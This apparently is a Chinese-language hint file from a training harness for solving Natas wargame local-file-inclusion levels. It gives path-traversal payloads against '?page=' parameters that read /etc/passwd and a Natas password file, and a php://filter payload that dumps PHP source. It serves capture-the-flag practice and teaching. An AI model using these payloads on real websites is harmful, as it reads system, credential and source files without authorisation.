---
source: "harness 自建（Natas 本地文件包含关卡形态，训练指引阶段一主题）"
version: "1.0"
category: web
---

# Natas：本地文件包含（?page= 型关卡）

## 一句话做法（natas lfi page include 本地文件包含）

页面有 `?page=` / `?file=` 这类参数，或源码里有 `include($_GET["page"])` →
把 `../../` 叠上去读 `/etc/...`；PHP 报错里的绝对路径能告诉你叠几层。

要提交的是**参数值**，不是本地读文件：

```
?page=../../../../etc/passwd
?page=php://filter/convert.base64-encode/resource=index.php   # 读源码
```

检索词：natas lfi page include 本地文件包含 路径穿越


## 识别

- 页面有多个可切换的页面（`Home` / `About` 之类），链接形如
  `index.php?page=about`；
- 源码里有 `include($_GET["page"])` 或 `include("includes/" . $page . ".inc")`；
- PHP 报错里出现脚本的**绝对路径**（`in /var/www/natas/natas7/index.php on line 21`）。

## 做法

### 读任意文件

```
GET /?page=../../../../../../etc/passwd
```

层数没数对就试更多或更少的 `../`。有绝对路径的话直接数：
`/var/www/natas/natas7/index.php` 到 `/` 是 **4 层**。

### 读源码（比读输出更有用）

```
GET /?page=php://filter/convert.base64-encode/resource=index.php
```

返回 base64，解出来就是 PHP 源码。

### 页面里点名了文件

页面注释或源码里出现的路径（`/etc/natas_webpass/natas8`、
`includes/secret.inc`）就是目标，用同一个包含参数去取它。

## 常见形式

| 参数名 | 例子 |
| --- | --- |
| `page` | `/?page=../../etc/passwd` |
| `file` | `/?file=../../etc/passwd` |
| `lang` | `/?lang=../../etc/passwd` |
| `view` | `/?view=../../etc/passwd` |

注意后缀：源码若写的是 `include("includes/" . $page . ".inc")`，
那读 `/etc/passwd` 时要把 `.inc` 拼回去，或改成读一个不带后缀的路径。

## 注意

- 页面只显示 include 出来的内容，**stdout 之外的东西看不到**；
- 目标文件不在预期位置时，多半是层数或后缀不对，而不是没有这个漏洞。
